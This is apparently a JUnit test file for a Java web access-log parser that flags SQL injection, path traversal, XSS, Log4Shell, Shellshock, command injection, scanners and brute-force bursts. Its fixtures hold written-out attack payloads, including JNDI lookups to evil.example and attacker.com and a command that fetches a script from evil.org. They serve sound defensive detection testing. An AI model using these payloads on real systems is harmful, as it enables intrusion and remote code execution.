package com.logtrace;

import com.logtrace.model.LogEvent;
import com.logtrace.service.AccessLogParser;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDateTime;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;

class AccessLogParserTest {

    private final AccessLogParser parser = new AccessLogParser();

    @Test
    void sha256HexSupportsExactRawBytesAndStringDelegation() {
        String digest = AccessLogParser.sha256Hex("hello-logtrace");
        assertEquals(64, digest.length());
        assertEquals(digest, AccessLogParser.sha256Hex("hello-logtrace".getBytes(StandardCharsets.UTF_8)));
        assertNotEquals(digest, AccessLogParser.sha256Hex("different"));
        assertEquals("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                AccessLogParser.sha256Hex(""));
        assertEquals("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                AccessLogParser.sha256Hex((byte[]) null));

        // Non-UTF-8 byte sequence hashes exact bytes without replacement-character distortion (F-14)
        byte[] rawBinary = new byte[]{(byte) 0xFF, (byte) 0xFE, 0x41, 0x0A};
        String rawDigest = AccessLogParser.sha256Hex(rawBinary);
        String corruptedStringDigest = AccessLogParser.sha256Hex(new String(rawBinary, StandardCharsets.UTF_8));
        assertNotEquals(corruptedStringDigest, rawDigest);
    }

    @Test
    void parseAndHashStreamsInputAndComputesExactByteSha256() throws IOException {
        String log = "\uFEFF45.33.32.156 - - [10/Oct/2025:09:01:00 +0900] \"GET /items?id=1' OR 1=1-- HTTP/1.1\" 200 120 \"-\" \"sqlmap/1.7\"\r\n"
                + "192.168.1.50 - - [10/Oct/2025:09:02:00 +0900] \"GET /health HTTP/1.1\" 200 32 \"-\" \"curl/8.4\"\r\n";
        byte[] rawBytes = log.getBytes(StandardCharsets.UTF_8);

        AccessLogParser.StreamParseResult streamRes = parser.parseAndHash(new ByteArrayInputStream(rawBytes));
        assertEquals(AccessLogParser.sha256Hex(rawBytes), streamRes.sha256Hex());
        assertEquals(2, streamRes.parseResult().getTotalLines());
        assertEquals(2, streamRes.parseResult().getParsedLines());
        // 1 suspicious line matched 2 rules (SQLI + SCANNER_UA) -> suspiciousLineCount=1, events=2 (F-2)
        assertEquals(1, streamRes.parseResult().getSuspiciousLineCount());
        assertEquals(2, streamRes.parseResult().getSuspiciousEvents().size());
        assertTrue(streamRes.parseResult().getIpSummaries().get("45.33.32.156").isHas2xxDirectPayload());
    }

    @Test
    void safeUrlDecodeHandlesEncodedDoubleEncodedAndMalformedPercent() {
        assertEquals("/search?q=' OR 1=1", AccessLogParser.safeUrlDecode("/search?q=%27%20OR%201=1"));
        assertEquals("/../../etc/passwd", AccessLogParser.safeUrlDecode("/%252e%252e%252f%252e%252e%252fetc%252fpasswd"));
        String malformed = "/search?q=100%ZZ&x=%27%20OR%201=1%";
        String decoded = AccessLogParser.safeUrlDecode(malformed);
        assertTrue(decoded.contains("100%ZZ"));
        assertTrue(decoded.contains("' OR 1=1"));
    }

    @Test
    void parsesCombinedAndCommonFormatsAndNormalizesTimezonesToAsiaSeoul() {
        String log = String.join("\n",
                "45.33.32.156 - - [10/Oct/2025:00:30:00 +0000] \"GET /etc/passwd HTTP/1.1\" 403 2326 \"https://example.com\" \"Mozilla/5.0\"",
                "192.168.1.50 - frank [10/Oct/2025:09:30:00 +0900] \"POST /api/ping HTTP/1.1\" 204 -"
        );
        AccessLogParser.ParseResult result = parser.parse(log);
        assertEquals(2, result.getTotalLines());
        assertEquals(2, result.getParsedLines());

        AccessLogParser.IpLogSummary utcSummary = result.getIpSummaries().get("45.33.32.156");
        AccessLogParser.IpLogSummary kstSummary = result.getIpSummaries().get("192.168.1.50");
        assertEquals(LocalDateTime.of(2025, 10, 10, 9, 30, 0), utcSummary.getFirstSeenAt());
        assertEquals(utcSummary.getFirstSeenAt(), kstSummary.getFirstSeenAt());

        LogEvent event = result.getSuspiciousEvents().get(0);
        assertEquals("GET", event.getHttpMethod());
        assertEquals("/etc/passwd", event.getRequestUri());
        assertEquals(403, event.getStatusCode());
        assertEquals(2326L, event.getResponseBytes());
        assertEquals("2025-10-10 09:30:00", event.getEventTimeFormatted());
    }

    @Test
    void detectsAllEightAttackRulesIncludingCmdRce() {
        String log = String.join("\n",
                "198.235.24.130 - - [10/Oct/2025:09:00:01 +0900] \"GET /home HTTP/1.1\" 200 512 \"-\" \"Mozilla/5.0\"",
                "45.33.32.156 - - [10/Oct/2025:09:01:00 +0900] \"GET /items?id=1%27%20OR%201=1 HTTP/1.1\" 500 120 \"-\" \"Mozilla/5.0\"",
                "45.33.32.156 - - [10/Oct/2025:09:02:00 +0900] \"GET /download?f=..%2f..%2fetc%2fpasswd HTTP/1.1\" 403 99 \"-\" \"Mozilla/5.0\"",
                "91.240.118.172 - - [10/Oct/2025:09:03:00 +0900] \"GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1\" 200 400 \"-\" \"Mozilla/5.0\"",
                "202.30.50.51 - - [10/Oct/2025:09:04:00 +0900] \"GET /.env HTTP/1.1\" 404 150 \"-\" \"curl/8.0\"",
                "185.220.101.1 - - [10/Oct/2025:09:05:00 +0900] \"GET /products?id=2 HTTP/1.1\" 200 300 \"-\" \"sqlmap/1.7.2\"",
                "185.220.101.1 - - [10/Oct/2025:09:06:00 +0900] \"GET /api?x=${jndi:ldap://evil.example/a} HTTP/1.1\" 400 110 \"-\" \"Mozilla/5.0\""
        );

        AccessLogParser.ParseResult result = parser.parse(log);
        assertEquals(7, result.getTotalLines());
        assertEquals(7, result.getParsedLines());
        assertEquals(6, result.getSuspiciousLineCount());
        assertEquals(6, result.getSuspiciousEvents().size());

        Map<String, AccessLogParser.IpLogSummary> summaries = result.getIpSummaries();
        assertEquals(0, summaries.get("198.235.24.130").getSuspiciousRequests());
        assertTrue(summaries.get("45.33.32.156").getAttackTypes().contains(AccessLogParser.ATTACK_SQLI));
        assertTrue(summaries.get("45.33.32.156").getAttackTypes().contains(AccessLogParser.ATTACK_PATH_TRAVERSAL));
        assertFalse(summaries.get("45.33.32.156").isHas2xxDirectPayload());
        assertTrue(summaries.get("91.240.118.172").getAttackTypes().contains(AccessLogParser.ATTACK_XSS));
        assertTrue(summaries.get("91.240.118.172").isHas2xxDirectPayload());
        assertTrue(summaries.get("202.30.50.51").getAttackTypes().contains(AccessLogParser.ATTACK_SENSITIVE_FILE_SCAN));
        assertTrue(summaries.get("185.220.101.1").getAttackTypes().contains(AccessLogParser.ATTACK_SCANNER_UA));
        assertTrue(summaries.get("185.220.101.1").getAttackTypes().contains(AccessLogParser.ATTACK_CMD_RCE));
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "/items?id=1+UNION+ALL+SELECT+1,2",
            "/items?id=1/**/UNION/**/SELECT/**/1",
            "/items?id=1%27%20AND%20%271%27=%271",
            "/items?id=1;DROP+TABLE+users",
            "/items?id=\" OR \"1\"=\"1",
            "/api/articles?id=12' OR 1=1--",
            "/products?cat=1+AND+SLEEP(5)--",
            "/db?q=waitfor+delay+'0:0:5'"
    })
    void sqliRegexAndCommentNormalizationCatchesEvasionPayloads(String uri) {
        String line = "45.33.32.156 - - [10/Oct/2025:12:00:00 +0900] \"GET " + uri + " HTTP/1.1\" 403 120 \"-\" \"Mozilla/5.0\"";
        AccessLogParser.ParseResult result = parser.parse(line);
        assertEquals(1, result.getSuspiciousLineCount(), "Expected SQLI detection for URI: " + uri);
        assertTrue(result.getIpSummaries().get("45.33.32.156").getAttackTypes().contains(AccessLogParser.ATTACK_SQLI));
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "/docs/page?a=1=1",
            "/search?q=fish+and+chips",
            "/catalog?sort=price&order=asc",
            "/.github/workflows/ci.yml",
            "/.gitignore",
            "/articles/sql-optimization-guide"
    })
    void eliminatesFalsePositivesOnBenignQueryStringsAndGithubWorkflows(String uri) {
        String line = "45.33.32.156 - - [10/Oct/2025:12:00:00 +0900] \"GET " + uri + " HTTP/1.1\" 200 512 \"-\" \"Mozilla/5.0\"";
        AccessLogParser.ParseResult result = parser.parse(line);
        assertEquals(0, result.getSuspiciousLineCount(), "Expected 0 false positives for benign URI: " + uri);
        assertTrue(result.getSuspiciousEvents().isEmpty());
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "GET /?x=%24%7Bjndi%3Aldap%3A//attacker.com/exp%7D HTTP/1.1\" 400 90 \"-\" \"Mozilla/5.0\"",
            "GET /cgi-bin/status HTTP/1.1\" 500 120 \"-\" \"() { :;}; /bin/bash -c /usr/bin/id\"",
            "GET /ping?ip=127.0.0.1;wget+http://evil.org/s.sh HTTP/1.1\" 200 64 \"-\" \"Mozilla/5.0\"",
            "GET /diag?cmd=test|sh HTTP/1.1\" 200 64 \"-\" \"Mozilla/5.0\"",
            "GET /exec?run=`id` HTTP/1.1\" 200 64 \"-\" \"Mozilla/5.0\"",
            "GET /run?shell=/bin/sh HTTP/1.1\" 403 64 \"-\" \"Mozilla/5.0\""
    })
    void detectsLog4ShellShellshockAndCommandInjectionPayloads(String requestTail) {
        String line = "185.220.101.1 - - [10/Oct/2025:12:05:00 +0900] \"" + requestTail;
        AccessLogParser.ParseResult result = parser.parse(line);
        assertEquals(1, result.getSuspiciousLineCount());
        assertTrue(result.getIpSummaries().get("185.220.101.1").getAttackTypes().contains(AccessLogParser.ATTACK_CMD_RCE));
    }

    @Test
    void slidingTenMinuteWindowPreventsMultiDayFalsePositivesWhileCatchingBursts() {
        StringBuilder sb = new StringBuilder();
        // 5 auth failures spread across 5 separate days -> MUST NOT trigger BRUTE_FORCE_AUTH (D-3)
        for (int day = 10; day < 15; day++) {
            sb.append("198.235.24.130 - - [").append(day)
                    .append("/Oct/2025:10:00:00 +0900] \"POST /login HTTP/1.1\" 401 42 \"-\" \"Mozilla/5.0\"\n");
        }
        // 5 auth failures within 4 minutes -> MUST trigger BRUTE_FORCE_AUTH
        for (int min = 0; min < 5; min++) {
            int code = (min % 2 == 0) ? 401 : 403;
            sb.append("185.220.101.1 - - [10/Oct/2025:11:0").append(min)
                    .append(":00 +0900] \"POST /api/login HTTP/1.1\" ").append(code)
                    .append(" 42 \"-\" \"Mozilla/5.0\"\n");
        }
        // 10 404s spread 15 minutes apart (total 135 minutes) -> MUST NOT trigger EXCESSIVE_404
        for (int i = 0; i < 10; i++) {
            int hour = 12 + (i * 15) / 60;
            int min = (i * 15) % 60;
            sb.append("91.240.118.172 - - [10/Oct/2025:").append(String.format("%02d:%02d", hour, min))
                    .append(":00 +0900] \"GET /old-").append(i)
                    .append(" HTTP/1.1\" 404 128 \"-\" \"Mozilla/5.0\"\n");
        }
        // 10 404s within 9 minutes -> MUST trigger EXCESSIVE_404
        for (int i = 0; i < 10; i++) {
            sb.append("45.33.32.156 - - [10/Oct/2025:16:0").append(i)
                    .append(":00 +0900] \"GET /fuzz-").append(i)
                    .append(" HTTP/1.1\" 404 128 \"-\" \"Mozilla/5.0\"\n");
        }

        AccessLogParser.ParseResult result = parser.parse(sb.toString());
        Map<String, AccessLogParser.IpLogSummary> summaries = result.getIpSummaries();

        assertFalse(summaries.get("198.235.24.130").getAttackTypes().contains(AccessLogParser.ATTACK_BRUTE_FORCE_AUTH));
        assertEquals(0, summaries.get("198.235.24.130").getSuspiciousRequests());

        assertTrue(summaries.get("185.220.101.1").getAttackTypes().contains(AccessLogParser.ATTACK_BRUTE_FORCE_AUTH));
        assertEquals(5, summaries.get("185.220.101.1").getSuspiciousRequests());

        assertFalse(summaries.get("91.240.118.172").getAttackTypes().contains(AccessLogParser.ATTACK_EXCESSIVE_404));
        assertEquals(0, summaries.get("91.240.118.172").getSuspiciousRequests());

        assertTrue(summaries.get("45.33.32.156").getAttackTypes().contains(AccessLogParser.ATTACK_EXCESSIVE_404));
        assertEquals(10, summaries.get("45.33.32.156").getSuspiciousRequests());
        assertEquals(15, result.getSuspiciousLineCount());
    }

    @Test
    void sampleLogFileHas95CleanLinesNoPublicDnsIpsAndExactSuspiciousLineSum() throws IOException {
        String sample = Files.readString(Path.of("sample-logs/sample_access.log"), StandardCharsets.UTF_8);
        assertFalse(sample.contains("1.1.1.1"), "Sample log must not blame Cloudflare DNS (U-8)");
        assertFalse(sample.contains("8.8.8.8"), "Sample log must not blame Google DNS (U-8)");

        AccessLogParser.ParseResult result = parser.parse(sample);
        assertEquals(95, result.getTotalLines());
        assertEquals(95, result.getParsedLines());

        int sumPerIpSuspicious = result.getIpSummaries().values().stream()
                .mapToInt(AccessLogParser.IpLogSummary::getSuspiciousRequests)
                .sum();
        assertEquals(sumPerIpSuspicious, result.getSuspiciousLineCount());
        assertTrue(result.getSuspiciousLineCount() < result.getSuspiciousEvents().size(),
                "Multi-rule lines should create more rule events than distinct suspicious lines (F-2)");
    }

    @Test
    void doesNotTriggerBruteForceOnWaf403NonAuthPathsAndSkipsMalformedLines() {
        StringBuilder sb = new StringBuilder("\ninvalid-log-line\n");
        for (int i = 0; i < 6; i++) {
            sb.append("91.240.118.172 - - [10/Oct/2025:10:05:0").append(i)
                    .append(" +0900] \"GET /download?file=../../etc/passwd HTTP/1.1\" 403 99 \"-\" \"Mozilla/5.0\"\n");
        }
        AccessLogParser.ParseResult result = parser.parse(sb.toString());
        assertEquals(7, result.getTotalLines());
        assertEquals(6, result.getParsedLines());
        AccessLogParser.IpLogSummary summary = result.getIpSummaries().get("91.240.118.172");
        assertTrue(summary.getAttackTypes().contains(AccessLogParser.ATTACK_PATH_TRAVERSAL));
        assertFalse(summary.getAttackTypes().contains(AccessLogParser.ATTACK_BRUTE_FORCE_AUTH));
    }
}
